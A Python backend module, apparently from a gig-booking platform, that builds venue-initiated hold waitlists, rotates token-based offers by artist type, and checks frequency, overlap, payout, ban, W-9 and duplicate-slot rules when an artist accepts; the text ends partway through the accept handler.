"""Gig Hold feature — venue-initiated private offer cycle at gig creation.

Phase 1 (foundation) + Phase 2 (offers + email + scheduler advancement +
multi-slot fill-as-you-go).

Sibling to the existing post-cancellation waitlist. Shares the
gig_waitlist table via the `source` column:
  - source='cancellation' (legacy) — fires when a booked artist cancels
  - source='hold' (new) — venue picks N artists at gig creation,
    sequentially offers the gig 24h each. The same artist who accepts
    one slot can be re-offered remaining slots if the gig has more
    than one open slot.

State on gigs:
  gigs.status       stays 'open' throughout (so the normal booking flow,
                    contract flow, transaction flow apply on acceptance
                    unchanged)
  gigs.hold_status  'active'    : currently in offer cycle
                    'exhausted' : everyone declined, venue must decide
                    NULL        : not a held gig (or hold cleared)

Visibility: gigs.status='open' AND hold_status IS NULL → visible to
artist search. Active+exhausted holds hidden until venue resolves.
"""
import logging
import re
import secrets
from typing import Optional

from backend.services import gig_pay as _gp

logger = logging.getLogger("gigsfill.gig_hold")


# ──────────────────────────────────────────────────────────────────────
# Public API used by routes/gigs.py:create_gig + the scheduler
# ──────────────────────────────────────────────────────────────────────


def create_hold_waitlist(db, gig_id: int, artist_ids: list, send_email_now: bool,
                         offer_window_hours: int = 24, defer_kickoff: bool = False):
    """Called from create_gig after the gig row + slot rows are inserted.

    artist_ids: ordered list of preferred-artist ids (length 1 = single-
                artist hold; length N = waitlist). Position 0 = first offer.
    send_email_now: True → send the first offer email immediately.
                    False → start the offer rotation IN-APP only (token,
                    expiration, "on the clock" status all set) but skip
                    the initial SMTP email. The 12h reminder + eventual
                    expiry still run via the scheduler; the artist sees
                    the offer in their Pending Offers banner + gig modal
                    Pending Offer panel.
                    BEFORE Jun 2026 this branch left every row at
                    offer_sent=0 / no token — so all artists showed as
                    "Queued" forever and the banner/modal couldn't find
                    the current offer holder.
    offer_window_hours: default 24.
    """
    from sqlalchemy import text
    if not artist_ids:
        return
    db.execute(
        text("""UPDATE gigs SET hold_status = 'active',
                                hold_offer_window_hours = :hrs,
                                hold_email_artists = :em,
                                hold_created_at = CURRENT_TIMESTAMP
                WHERE id = :gid"""),
        {"gid": gig_id, "hrs": int(offer_window_hours), "em": 1 if send_email_now else 0},
    )
    # Freq-policy waiver for the hold (Jun 2026 — Hold-Gig add-artist UX).
    # If the venue picked ANY artist who is currently under the venue's
    # frequency policy at this gig date, set `gigs.frequency_exempt = 1`
    # so the accept-side pre-book gate doesn't reject them when their
    # offer fires. The venue picker shows a chip + summary note so this
    # behavior is explicit, not hidden. Idempotent — running on a gig
    # already exempt is a no-op.
    #
    # Series mode (Jul 2026 — Phase 5): SKIP the auto-exempt write. In
    # series mode the artist sees a bundled-offer modal that greys out
    # dates within the venue's frequency window per their picks.
    # Auto-exempting the gig would defeat the frequency rule across
    # the whole series — not what the venue wants when they've ticked
    # both Hold AND Recurring. Series mode = freq still applies per
    # the artist's final pick. Per-instance waitlist rows still get
    # inserted below; the only thing skipped is the gigs.frequency_exempt
    # = 1 write.
    _skip_freq_exempt = bool(defer_kickoff)
    try:
        _gig_row = db.execute(
            text("""SELECT g.date, g.venue_id, COALESCE(g.frequency_exempt, 0) as fx
                    FROM gigs g WHERE g.id = :gid"""),
            {"gid": gig_id}
        ).mappings().first()
        if _gig_row and not int(_gig_row["fx"] or 0):
            _gid_str = str(_gig_row["date"])[:10]
            _venue_id = _gig_row["venue_id"]
            _venue_default = db.execute(
                text("SELECT artist_frequency_days FROM venues WHERE id = :vid"),
                {"vid": _venue_id}
            ).scalar() or 0
            _any_under = False
            for _aid in artist_ids:
                # 2026-09-29: added `pa.status = 'approved'`, matching the
                # pay-override reads below and at line ~556. Without it any
                # preferred_artists row applied its frequency override —
                # including `invited` (artist hasn't accepted yet), `denied`
                # and `revoked`. Now that venue-initiated invitations write
                # `status='invited'`, non-approved rows are common, so a
                # merely-invited artist could silently relax or tighten the
                # venue's booking-frequency gate. No approved row → no row
                # returned → falls back to the venue default, as intended.
                _row = db.execute(
                    text("""SELECT COALESCE(pa.frequency_days_override, v.artist_frequency_days) as freq_days
                            FROM preferred_artists pa
                            JOIN venues v ON v.id = pa.venue_id
                            WHERE pa.venue_id = :vid AND pa.artist_id = :aid
                              AND pa.status = 'approved'"""),
                    {"vid": _venue_id, "aid": int(_aid)}
                ).mappings().first()
                _fd = (_row["freq_days"] if _row else _venue_default) or 0
                if int(_fd) <= 0:
                    continue
                # Jul 2026 refactor: dropped `g.artist_id = :aid` OR-leg.
                # Slot-only covers both shapes post-backfill.
                _booked = db.execute(text("""
                    SELECT g.date FROM gigs g
                    JOIN gig_slots gs ON gs.gig_id = g.id AND gs.artist_id = :aid
                    WHERE g.venue_id = :vid
                      AND g.id != :gid
                      AND gs.status IN ('booked','pending_contract','awaiting_venue_contract','pending_venue_approval')
                    ORDER BY ABS(julianday(g.date) - julianday(:date)) ASC
                    LIMIT 1
                """), {"vid": _venue_id, "gid": gig_id, "aid": int(_aid),
                       "date": _gid_str}).mappings().first()
                if not _booked:
                    continue
                from datetime import datetime as _dt
                _d1 = _dt.strptime(_gid_str, "%Y-%m-%d").date()
                _d2 = _dt.strptime(str(_booked["date"])[:10], "%Y-%m-%d").date()
                if abs((_d1 - _d2).days) <= int(_fd):
                    _any_under = True
                    break
            if _any_under and not _skip_freq_exempt:
                db.execute(
                    text("UPDATE gigs SET frequency_exempt = 1 WHERE id = :gid"),
                    {"gid": gig_id}
                )
                logger.info(f"[HOLD] gig={gig_id} frequency_exempt=1 set (hold list contains under-freq artist)")
    except Exception as _fxe:
        logger.warning(f"[HOLD] freq-exempt check failed for gig={gig_id}: {_fxe}")

    for i, aid in enumerate(artist_ids):
        try:
            db.execute(
                text("""INSERT INTO gig_waitlist
                          (gig_id, artist_id, source, position, notified)
                        VALUES (:gid, :aid, 'hold', :pos, 0)"""),
                {"gid": gig_id, "aid": int(aid), "pos": i},
            )
        except Exception as e:
            logger.warning(f"[HOLD] skipped duplicate artist={aid} on gig={gig_id}: {e}")
    db.commit()
    # Series mode: don't fire per-gig rotation — the series-start
    # endpoint will fire ONE bundled offer per artist across the whole
    # series (Jul 2026). Waitlist rows are staged and hold_status is
    # 'active', so the gig is hidden from public search while waiting.
    if defer_kickoff:
        return
    # Always advance to put the first artist "on the clock" — the
    # email-or-not toggle only gates the email send, not the rotation
    # state machine. send_email=False still sets offer_sent, token,
    # and expiration so the banner/modal Pending Offer surfaces work.
    send_next_hold_offer(db, gig_id, send_email=bool(send_email_now))


def send_next_hold_offer(db, gig_id: int, send_email: Optional[bool] = None) -> list:
    """Parallel-per-type hold rotation (Jun 2026 — Option A).

    A gig with N distinct open slot artist_types runs N independent
    rotations. Each rotation's "next" is the lowest-position waitlist
    artist whose artist_type matches the bucket — and we fire offers
    for every bucket that has no in-flight offer yet. So a gig with
    {Live Band, DJ} slots and a queue [LB1, LB2, LB3, DJ1] fires LB1
    and DJ1 immediately at hold start. LB2 and LB3 wait until LB1
    responds; DJ1 doesn't sit behind the Live Band queue.

    The venue's position order is still respected WITHIN each bucket.
    Across buckets, parallelism wins: the lowest-position artist of
    each open-slot type is offered without waiting for the others.

    Up to 4 buckets in practice (the platform's artist_types: Live
    Band, DJ, Comedian, Trivia Host).

    send_email (Jun 2026):
      - None (default): use the gig's stored `hold_email_artists`
        preference (set at create-time). Downstream advances respect
        the venue's original choice without re-threading the flag.
      - True/False: explicit override.

    Returns the list of artist_ids offered THIS call. Empty list when
    every bucket is either in-flight or has no remaining candidates;
    if NOTHING is active across all buckets, marks hold exhausted
    and fires the venue email.
    """
    # 2026-11-24, the owner: *"no artists should get notifications about
    # anything until venue is active."* Every offer here carries an
    # accept link to the gig, and `block_gig_if_venue_hidden` refuses an
    # artist-facing read of a hidden venue's gig -- so the mail would
    # land on a page the act cannot open.
    #
    # Rows CAN exist at a hidden venue: an artist joins a waitlist while
    # the venue is live, the venue then switches itself off. The rows are
    # left alone -- they are the act's own standing interest and the
    # rotation resumes when the venue comes back -- but nothing goes out
    # meanwhile.
    #
    # Falls OPEN on a lookup error, like every other gate on this rule.
    try:
        # `text` is imported per-function in this module, not at module
        # level -- the first version of this gate relied on a global that
        # does not exist, the NameError landed in the `except` below, and
        # the gate fell OPEN while looking correct. A broad `except`
        # around a block that can raise a NameError turns a coding
        # mistake into a graceful degradation, which is the worst way to
        # be wrong. Caught by the test the same minute.
        from sqlalchemy import text as _sa_text
        from backend.services.gig_visibility import venue_is_live as _gv_vil
        _vrow = db.execute(
            _sa_text("SELECT venue_id FROM gigs WHERE id = :g"),
            {"g": gig_id}).first()
        if _vrow and not _gv_vil(db, int(_vrow[0])):
            logger.info("[HOLD] gig %s is at a venue that is not live; "
                        "no offer goes out", gig_id)
            return []
    except Exception as _live_err:
        logger.warning("[HOLD] live check fell open for gig %s: %s",
                       gig_id, _live_err)

    from sqlalchemy import text
    # Open slot types still needing an artist. DISTINCT keeps two
    # Live Band slots from running two parallel LB rotations — one
    # bucket per artist_type. The matching artist sees ALL their
    # matching open slots in the offer email and picks one.
    open_type_rows = db.execute(
        text("""SELECT DISTINCT artist_type FROM gig_slots
                WHERE gig_id = :gid AND status = 'open' AND artist_type IS NOT NULL"""),
        {"gid": gig_id}
    ).mappings().all()
    if not open_type_rows:
        # No open slots left → hold is fully booked. Treat as exhausted
        # so the venue gets the wrap-up notification path.
        _mark_exhausted_and_notify(db, gig_id)
        return []
    gig_pref = db.execute(
        text("""SELECT COALESCE(hold_offer_window_hours, 24) as win,
                       COALESCE(hold_email_artists, 1) as email_on
                FROM gigs WHERE id = :gid"""),
        {"gid": gig_id},
    ).mappings().first()
    win = gig_pref["win"] if gig_pref else 24
    if send_email is None:
        send_email = bool(int(gig_pref["email_on"] or 0)) if gig_pref else True

    offered_ids: list = []
    any_active = False  # any bucket has live in-flight OR brand-new offer

    for ot in open_type_rows:
        artist_type = ot["artist_type"]
        # In-flight check per bucket: is there already an unresolved
        # offer to an artist of this type? If yes, don't double-offer —
        # let the existing offer run out / get a response first.
        in_flight = db.execute(
            text("""SELECT wl.id FROM gig_waitlist wl
                    JOIN artists a ON a.id = wl.artist_id
                    WHERE wl.gig_id = :gid AND wl.source = 'hold'
                      AND wl.offer_sent = 1 AND wl.offer_declined = 0
                      AND a.artist_type = :t
                    LIMIT 1"""),
            {"gid": gig_id, "t": artist_type}
        ).first()
        if in_flight:
            any_active = True
            continue
        # Next unmoved artist matching this type, lowest position wins.
        row = db.execute(
            text("""SELECT wl.id, wl.artist_id, wl.position FROM gig_waitlist wl
                    JOIN artists a ON a.id = wl.artist_id
                    WHERE wl.gig_id = :gid AND wl.source = 'hold'
                      AND wl.offer_sent = 0 AND wl.offer_declined = 0
                      AND a.artist_type = :t
                    ORDER BY wl.position ASC LIMIT 1"""),
            {"gid": gig_id, "t": artist_type}
        ).mappings().first()
        if not row:
            # No candidates left for this slot type — bucket is dead
            # but other buckets may still fire.
            continue
        token = secrets.token_urlsafe(24)
        # Python-computed expires_at (#20 audit fix: cross-engine; the
        # SQLite-only datetime('now','+X hours') would fail on Postgres
        # prod since the compat shim doesn't translate functions).
        from datetime import datetime as _dt, timedelta as _td
        _expires_at = (_dt.utcnow() + _td(hours=int(win or 24))).strftime("%Y-%m-%d %H:%M:%S")
        db.execute(
            text("""UPDATE gig_waitlist
                    SET offer_sent = 1,
                        offer_sent_at = CURRENT_TIMESTAMP,
                        offer_expires_at = :exp,
                        offer_token = :tok,
                        notified = 1,
                        notified_at = CURRENT_TIMESTAMP
                    WHERE id = :id"""),
            {"id": row["id"], "tok": token, "exp": _expires_at},
        )
        db.commit()
        aid = int(row["artist_id"])
        offered_ids.append(aid)
        any_active = True
        logger.info(
            f"[HOLD] gig={gig_id} offered to artist={aid} bucket={artist_type!r} "
            f"(position={row['position']}, token={token[:8]}..., "
            f"email={'on' if send_email else 'off'})"
        )
        if send_email:
            # _send_hold_offer_email may auto-decline + re-call
            # send_next_hold_offer if THIS artist has no matching slot
            # (band_formats/styles mismatch within the same artist_type).
            # That recursion is fine: it advances only that bucket.
            _send_hold_offer_email(db, gig_id=gig_id, artist_id=aid, token=token, is_reminder=False)

    if not any_active:
        _mark_exhausted_and_notify(db, gig_id)
    return offered_ids


#: How much of an artist's decline note is kept.
#:
#: Generous, because this is somebody explaining themselves to a venue
#: they want to work with again and a box that cuts them off mid-sentence
#: reads as not wanting to hear it. Capped at all because the value is
#: free text from an unauthenticated page and lands in an email body and
#: an Activity Center row.
DECLINE_REASON_MAX = 1000


def respond_to_hold_offer(db, token: str, action: str, slot_id: Optional[int] = None,
                          decline_reason: Optional[str] = None):
    """Token-based accept/decline endpoint handler. Called by
    routes/gigs.py:respond_hold (added in this phase).

    action='accept' + slot_id: book the specified slot for this artist.
                                If the gig has more open slots after,
                                advance to the next artist on the waitlist
                                (same artist isn't re-offered).
    action='decline':           mark the offer declined, advance to
                                next artist.

    Returns a dict with `ok` + a human-readable `message` + (on accept)
    the booked slot_id. Idempotent: a token that's been used returns
    a friendly "already responded" message instead of erroring.
    """
    from sqlalchemy import text
    row = db.execute(
        text("""SELECT wl.id as wl_id, wl.gig_id, wl.artist_id, wl.offer_expires_at,
                       wl.offer_declined, wl.notified_at, wl.picked_slot_id,
                       g.hold_status, g.status as gig_status, g.is_multi_slot,
                       g.venue_id, COALESCE(g.is_draft, 0) as is_draft
                FROM gig_waitlist wl
                JOIN gigs g ON g.id = wl.gig_id
                WHERE wl.offer_token = :tok AND wl.source = 'hold'
                LIMIT 1"""),
        {"tok": token}
    ).mappings().first()
    if not row:
        return {"ok": False, "message": "This offer link isn't valid. It may have been replaced by a newer offer."}
    # 2026-11-20: the FOURTH booking door. CLAUDE.md names three --
    # `book_gig`, `book_slot`, `book_with_contract` -- and this token
    # endpoint is a fourth, which is why it had no draft gate and an
    # artist could book an unpublished gig through it. It cannot raise
    # `block_if_draft`'s 404: this handler answers a link in an email and
    # returns a rendered message, so it says so in the shape its own
    # caller already understands.
    if int(row["is_draft"] or 0):
        logger.warning(
            f"[HOLD] refused accept on DRAFT gig={row['gig_id']} "
            f"artist={row['artist_id']}")
        return {"ok": False,
                "message": "This date isn't open yet — the venue is still "
                           "putting its calendar together. Your offer is "
                           "still held; they'll be in touch when it goes "
                           "live."}
    # BEFORE the declined branch, because `cleanup_hold_records` winds a
    # cancelled night's offers down by setting `offer_declined = 1` -- so
    # an act clicking its link after the venue cancelled was told *"You
    # already responded to this offer"*, which it never did (2026-11-27).
    # The email now reaches them first either way; this is what the link
    # says when they press it anyway.
    if (row["gig_status"] or "") == "cancelled":
        return {"ok": False,
                "message": "That date has been cancelled by the venue, so "
                           "this offer is no longer open. Nothing was "
                           "booked \u2014 their other open dates are still on "
                           "your calendar."}
    if row["offer_declined"]:
        return {"ok": False, "message": "You already responded to this offer."}
    # Token expired?
    from datetime import datetime as _dt
    if row["offer_expires_at"]:
        exp_str = str(row["offer_expires_at"]).replace("T", " ").split(".")[0]
        try:
            exp_dt = _dt.strptime(exp_str, "%Y-%m-%d %H:%M:%S")
            if _dt.utcnow() > exp_dt:
                # 2026-11-25: "offered to the next artist" is only true
                # when there IS one. A line-up offer is sent to one act
                # for one slot with nobody queued behind it, so this page
                # told an act who clicked an hour late that the night was
                # gone when it was in fact open and the venue could offer
                # it to them again.
                _queued = None
                try:
                    _queued = db.execute(
                        text("""SELECT 1 FROM gig_waitlist
                                WHERE gig_id = :gid AND source = 'hold'
                                  AND offer_declined = 0
                                  AND artist_id != :aid
                                LIMIT 1"""),
                        {"gid": row["gig_id"], "aid": row["artist_id"]}
                    ).first()
                except Exception:
                    _queued = None
                return {"ok": False, "message": (
                    "This offer has expired. The gig has been offered to "
                    "the next artist."
                    if _queued else
                    "This offer has expired. The venue has been told \u2014 "
                    "get in touch with them if you can still play it.")}
        except Exception:
            pass
    if row["hold_status"] != "active":
        return {"ok": False, "message": "This hold is no longer active."}

    if action == "decline":
        # THE ACT'S OWN WORDS (2026-12-07), optional and free text.
        # Trimmed and capped here rather than at the form, because this
        # is the one door every decline goes through and a length the
        # page enforces is a length a POST can ignore.
        _note = (str(decline_reason or "").strip() or None)
        if _note and len(_note) > DECLINE_REASON_MAX:
            _note = _note[:DECLINE_REASON_MAX].rstrip() + "\u2026"
        try:
            db.execute(
                text("""UPDATE gig_waitlist SET offer_declined = 1,
                                                offer_expires_at = CURRENT_TIMESTAMP,
                                                decline_reason = :why
                        WHERE id = :wlid"""),
                {"wlid": row["wl_id"], "why": _note}
            )
        except Exception as _dre:
            # The column is additive and arrives with the schema run. A
            # database that has not had it yet must still be able to
            # DECLINE -- losing the note is a lost sentence, refusing the
            # decline leaves the night held and the venue waiting.
            logger.warning("[HOLD] decline_reason not stored (gig=%s): %s",
                           row["gig_id"], _dre)
            db.rollback()
            db.execute(
                text("""UPDATE gig_waitlist SET offer_declined = 1,
                                                offer_expires_at = CURRENT_TIMESTAMP
                        WHERE id = :wlid"""),
                {"wlid": row["wl_id"]}
            )
            _note = None
        db.commit()
        logger.info(f"[HOLD] gig={row['gig_id']} artist={row['artist_id']} declined"
                    + (" (with a reason)" if _note else ""))
        _clear_hold_offer_notification(db, row)
        _notify_venue_decline(db, gig_id=row["gig_id"], artist_id=row["artist_id"],
                              reason="declined", artist_note=_note)
        send_next_hold_offer(db, row["gig_id"])
        return {"ok": True, "message": "Thanks — we've let the venue know."}

    if action == "accept":
        # Multi-slot gigs with mixed types: filter to only slots this
        # specific artist can actually fill. A DJ artist offered a gig
        # with a Live Band slot + a DJ slot only sees the DJ slot.
        open_slots = _list_matching_open_slots(db, row["gig_id"], row["artist_id"])

        # ── a venue-picked offer is about ONE slot ─────────────────────
        # Ahead of the generic branches below: when the venue chose the
        # slot, every refusal here is about THAT slot, and the two ways it
        # can fail need two different sentences.
        _picked = row["picked_slot_id"]
        if _picked:
            _ps = db.execute(
                text("""SELECT id, status FROM gig_slots
                         WHERE id = :s AND gig_id = :g"""),
                {"s": int(_picked), "g": row["gig_id"]}).mappings().first()
            if not _ps or (_ps["status"] or "") != "open":
                # Filled, cancelled or deleted since Finalize checked it.
                # NOT re-homed onto another set: the venue picked a
                # specific slot and has to decide again.
                #
                # Which of those it is decides the sentence. A row that is
                # not there at all is a night the venue rewrote, not a set
                # somebody else took, and telling the act it was "filled"
                # sent them away from a date still open to them.
                return {"ok": False,
                        "message": picked_slot_message(
                            "filled" if _ps else "gone")}
            if slot_id and int(slot_id) != int(_picked):
                logger.warning(
                    "[HOLD] artist %s tried slot %s on gig %s but was "
                    "offered slot %s", row["artist_id"], slot_id,
                    row["gig_id"], _picked)
                return {"ok": False, "message":
                        "That is not the slot you were offered. Open the "
                        "link in your email again to accept the one the "
                        "venue picked for you."}
            _match = [x for x in open_slots if int(x["id"]) == int(_picked)]
            if not _match:
                # Open, but the act no longer matches it -- the venue
                # re-typed the slot after picking. Its own sentence,
                # because the fix is the venue's and not the act's.
                return {"ok": False,
                        "message": picked_slot_message("retyped")}
            chosen_picked = _match[0]
        else:
            chosen_picked = None

        if not open_slots:
            # Either no open slots at all OR none match this artist's
            # type. Both are dead-ends for this offer.
            any_open = _list_open_hold_slots(db, row["gig_id"])
            if not any_open:
                return {"ok": False, "message": "All slots on this gig have already been booked."}
            return {"ok": False, "message": "None of the open slots match your artist type."}
        # 2026-11-21: `picked_slot_id` was stored by `venue_lineup.pick`,
        # carried through `finalize`, reported on every screen -- and never
        # read here. This handler offered the artist EVERY open slot their
        # type matched, so on a two-band night the venue's plan was a
        # suggestion: it picks Act A for the 10pm headline at $400 and Act B
        # for the 7pm opener at $150, Act B accepts first, is shown both,
        # and takes the headline slot and its fee. The venue's decision was
        # silently overridden and the pay with it.
        #
        # `picked_slot_id IS NOT NULL` is the discriminator between the two
        # kinds of `source='hold'` row: a finalized pick ("the venue chose
        # this slot for you") and a rotation hold ("you are next, choose a
        # slot"). Resolved above; the rotation path below is untouched.
        chosen = chosen_picked
        if chosen is not None:
            pass
        elif slot_id:
            for s in open_slots:
                if int(s["id"]) == int(slot_id):
                    chosen = s
                    break
            if chosen is None:
                return {"ok": False, "message": "That slot is no longer available for your type — pick a different one."}
        elif len(open_slots) == 1:
            chosen = open_slots[0]
        else:
            return {"ok": False, "message": "This gig has more than one open slot — pick which one you want."}

        # ── Pre-book gates ─────────────────────────────────────────────
        # Mirror the gates book_slot runs before claiming the slot.
        # Skipping these means a hold-accepted artist could be booked
        # into a conflicting time, exceed the venue's frequency policy,
        # or land a booking they can't get paid for (Stripe Connect not
        # onboarded → transaction creation silently fails downstream).
        # Each gate raises a clear HTTPException-style result so the
        # accept landing page surfaces a useful message instead of just
        # 'something went wrong'.
        gig_for_checks = db.execute(
            text("SELECT venue_id, date, COALESCE(frequency_exempt,0) as frequency_exempt FROM gigs WHERE id = :gid"),
            {"gid": row["gig_id"]}
        ).mappings().first()
        gate_venue_id = gig_for_checks["venue_id"] if gig_for_checks else None
        gate_gig_date = gig_for_checks["date"] if gig_for_checks else None
        # Venue-set frequency-exempt waiver (set when a venue intentionally
        # adds an under-freq artist via Hold-Gig picker, mirroring book_gig
        # at routes/gigs.py:2407). Without this the auto-waiver is silently
        # ineffective: the artist accepts the offer and the freq gate below
        # 403s them anyway.
        gate_freq_exempt = bool((gig_for_checks or {}).get("frequency_exempt"))

        # 1. Time-overlap check — same helper book_slot uses.
        try:
            from backend.routes.gigs import _enforce_no_artist_time_overlap
            _enforce_no_artist_time_overlap(
                db, row["artist_id"], row["gig_id"], gate_venue_id,
                gate_gig_date, chosen.get("start_time"), chosen.get("end_time")
            )
        except Exception as _ovc:
            # _enforce_no_artist_time_overlap raises HTTPException(403)
            # on conflict; surface the message back to the artist.
            msg = getattr(_ovc, "detail", None) or str(_ovc) or "This slot overlaps another booking you already have."
            db.commit()
            return {"ok": False, "message": msg}

        # 2. Venue frequency-days policy. Mirrors book_slot:4577-4606
        # (same query shape, same waiver semantics). When the venue
        # explicitly added an under-freq artist via Hold-Gig picker,
        # `gigs.frequency_exempt=1` is stamped at queue-build time;
        # the venue's choice waives this gate.
        if gate_gig_date and not gate_freq_exempt:
            try:
                _gd_str = str(gate_gig_date)[:10]
                # 2026-09-29: `pa.status = 'approved'` added here too — same
                # bug as the queue-build read above. The `if not _freq_row`
                # fallback below already handles "no row" by reading the
                # venue default, so a non-approved row now takes that path.
                _freq_row = db.execute(
                    text("""SELECT COALESCE(pa.frequency_days_override, v.artist_frequency_days) as freq_days
                            FROM preferred_artists pa
                            JOIN venues v ON v.id = pa.venue_id
                            WHERE pa.venue_id = :vid AND pa.artist_id = :aid
                              AND pa.status = 'approved'"""),
                    {"vid": gate_venue_id, "aid": row["artist_id"]}
                ).mappings().first()
                if not _freq_row:
                    _vf = db.execute(
                        text("SELECT artist_frequency_days FROM venues WHERE id = :vid"),
                        {"vid": gate_venue_id}
                    ).mappings().first()
                    _freq_row = {"freq_days": (_vf or {}).get("artist_frequency_days")}
                _freq_days = _freq_row.get("freq_days") or 0
                # A HAND-BOOKED VENUE CHOSE THIS NIGHT ITSELF. See
                # `booking_mode.frequency_waived` for the whole reason;
                # in short, at a `venue_books` venue the act cannot
                # self-book at all, so the only way onto the calendar is
                # an offer the venue picked and sent -- and this gate
                # was refusing exactly that offer at the moment the act
                # accepted it (2026-12-02, after a signed contract).
                from backend.services import booking_mode as _bm_hold
                if _bm_hold.frequency_waived(db, gate_venue_id):
                    _freq_days = 0
                if _freq_days > 0:
                    # Jul 2026 refactor: dropped `g.artist_id = :aid` OR-leg.
                    # 2026-08-08 audit fix (same class as #5-7): outer
                    # `g.status IN` dropped partial multi-slot gigs from
                    # the freq check inside the hold-offer accept gate.
                    _close = db.execute(
                        text("""SELECT g.date FROM gigs g
                                JOIN gig_slots gs ON gs.gig_id = g.id AND gs.artist_id = :aid
                                WHERE g.venue_id = :vid AND g.id != :gid
                                  AND gs.status IN ('booked','pending_contract','awaiting_venue_contract','pending_venue_approval')
                                ORDER BY ABS(JULIANDAY(g.date) - JULIANDAY(:d)) LIMIT 1"""),
                        {"vid": gate_venue_id, "aid": row["artist_id"], "gid": row["gig_id"], "d": _gd_str}
                    ).mappings().first()
                    if _close:
                        from datetime import datetime as _dt_freq
                        _d1 = _dt_freq.strptime(_gd_str, "%Y-%m-%d")
                        _d2 = _dt_freq.strptime(str(_close["date"])[:10], "%Y-%m-%d")
                        _apart = abs((_d1 - _d2).days)
                        if _apart <= _freq_days:
                            db.commit()
                            # Mirror book_slot's error message — includes
                            # both direction (before/after) and the gap
                            # the venue actually needs.
                            _needed = _freq_days + 1 - _apart
                            _dir = "before" if _d2 > _d1 else "after"
                            return {"ok": False, "message":
                                f"This venue requires more than {_freq_days} days between performances. "
                                f"You have a gig {_dir} this one on {_d2.strftime('%b %d, %Y')}. "
                                f"Gigs must be at least {_needed} more day{'s' if _needed != 1 else ''} apart."}
            except Exception as _fe:
                logger.warning(f"[HOLD] frequency check failed for gig={row['gig_id']}: {_fe}")

        # 3. Stripe Connect onboarding gate. Same check book_slot runs
        # — without an onboarded payout account the booking lands but
        # _create_booking_transaction silently fails downstream and
        # the artist never gets paid. Better to block at the front door.
        # Test Mode removed (Jul 1 2026): hard-blocks unconditionally now.
        try:
            _eps = db.execute(
                text("""SELECT COALESCE(stripe_connect_onboarding_complete, 0) as ok
                        FROM entity_payment_settings
                        WHERE entity_type = 'artist' AND entity_id = :aid"""),
                {"aid": row["artist_id"]}
            ).mappings().first()
            if not _eps or not int(_eps["ok"] or 0):
                db.commit()
                return {"ok": False, "message":
                    "Your payout account isn't set up yet. Connect your Stripe account in your artist Payments tab, then come back and accept."}
        except Exception as _se:
            logger.warning(f"[HOLD] stripe gate check failed for gig={row['gig_id']}: {_se}")

        # Missing pre-book gates (Jul 1 2026 audit RED fix). The legacy
        # per-gig hold accept path relied on the venue only having
        # invited artists they'd already vetted, but that trust broke
        # once venues could seed queues from any artist source. Mirror
        # the same ban / W-9 / blackout / per-gig-dedupe checks that
        # book_slot and _book_one_series_pick already run. Cross-venue
        # time-overlap is already checked above (gate #1) and Stripe
        # Connect is checked immediately above.
        try:
            # Ban -- one gate (2026-11-21), see services/venue_bans for
            # why there is no longer a copy of this SELECT here.
            from backend.services.venue_bans import is_banned as _is_banned
            if _is_banned(db, gate_venue_id, row["artist_id"]):
                db.commit()
                return {"ok": False, "message":
                    "You are not permitted to book at this venue."}
            # W-9 if the venue requires one this calendar year
            _w9 = db.execute(
                text("SELECT require_w9 FROM venue_tax_settings WHERE venue_id = :vid"),
                {"vid": gate_venue_id}
            ).first()
            if _w9 and _w9[0]:
                from backend.utils import get_venue_timezone as _gvt
                _cy = _dt.now(_gvt(db, gate_venue_id)).year
                _w9r = db.execute(
                    text("SELECT tax_year FROM w9_forms WHERE entity_type='artist' AND entity_id=:aid ORDER BY tax_year DESC LIMIT 1"),
                    {"aid": row["artist_id"]}
                ).first()
                if not _w9r or _w9r[0] < _cy:
                    db.commit()
                    return {"ok": False, "message":
                        "This venue requires an up-to-date W-9 on file before booking."}
            # (2026-10-05) Artist blackout gate removed. Accepting a hold is a
            # band member's own click, and the member-availability warning
            # already names who is away; refusing outright denied a trio a gig
            # its drummer could not make.
            # Per-gig dedupe — one slot per artist per gig. Book_slot
            # (routes/gigs.py:4803) enforces this; hold-accept was
            # silently letting a second slot land.
            _dupe = db.execute(
                text("""SELECT id FROM gig_slots
                        WHERE gig_id = :gid AND artist_id = :aid AND id != :sid
                          AND status IN ('booked','pending_venue_approval','pending_contract','awaiting_venue_contract')"""),
                {"gid": row["gig_id"], "aid": row["artist_id"], "sid": chosen["id"]}
            ).first()
            if _dupe:
                db.commit()
                return {"ok": False, "message":
                    "You already have another slot on this gig — one slot per artist per gig."}
        except Exception as _ge:
            _msg = getattr(_ge, "detail", None) or str(_ge)
            logger.warning(f"[HOLD] pre-book gate raised for gig={row['gig_id']}: {_msg}")
            db.commit()
            return {"ok": False, "message": _msg or "Booking blocked — please try again."}

        # Apply pay override BEFORE booking. Rule (Jun 2026):
        #   - Flat slot → bump slot.pay to override if higher (always).
        #   - Door slot → bump guarantee_cents AND mirror into slot.pay
        #                 ONLY when slot.apply_override = 1 (default 0).
        # The flag is the venue's per-slot opt-in on the door config UI.
        _is_door = (chosen.get("deal_type") or "flat").lower() == "door"
        _door_opted_in = _is_door and int(chosen.get("apply_override") or 0) == 1
        if (not _is_door) or _door_opted_in:
            _ov = db.execute(
                text("""SELECT pay_dollars_override, pay_cents_override
                        FROM preferred_artists
                        WHERE venue_id = (SELECT venue_id FROM gigs WHERE id = :gid)
                          AND artist_id = :aid AND status = 'approved'"""),
                {"gid": row["gig_id"], "aid": row["artist_id"]}
            ).mappings().first()
            if _ov and _ov.get("pay_dollars_override") is not None:
                _override_pay = float(_ov["pay_dollars_override"]) + float(_ov.get("pay_cents_override") or 0) / 100
                if _is_door:
                    _current_gua = float(chosen.get("guarantee_cents") or 0) / 100.0
                    if _override_pay > _current_gua:
                        _new_gua_cents = int(round(_override_pay * 100))
                        db.execute(
                            text("UPDATE gig_slots SET guarantee_cents = :gc, pay = :pay WHERE id = :sid"),
                            {"gc": _new_gua_cents, "pay": _override_pay, "sid": chosen["id"]}
                        )
                        chosen = dict(chosen)
                        chosen["guarantee_cents"] = _new_gua_cents
                        chosen["pay"] = _override_pay
                else:
                    _current_pay = float(chosen.get("pay") or 0)
                    if _override_pay > _current_pay:
                        db.execute(
                            text("UPDATE gig_slots SET pay = :pay WHERE id = :sid"),
                            {"pay": _override_pay, "sid": chosen["id"]}
                        )
                        chosen = dict(chosen)
                        chosen["pay"] = _override_pay

        # Book the slot atomically. status='open' guard prevents another
        # accept from double-claiming the slot; the NOT EXISTS clause
        # prevents a parallel-tab race where the SAME artist could claim
        # two slots on the same gig before the Python-side dedupe check
        # above committed. Both rowcount=0 outcomes map to a user-facing
        # "someone else grabbed it" / "you already have this" message.
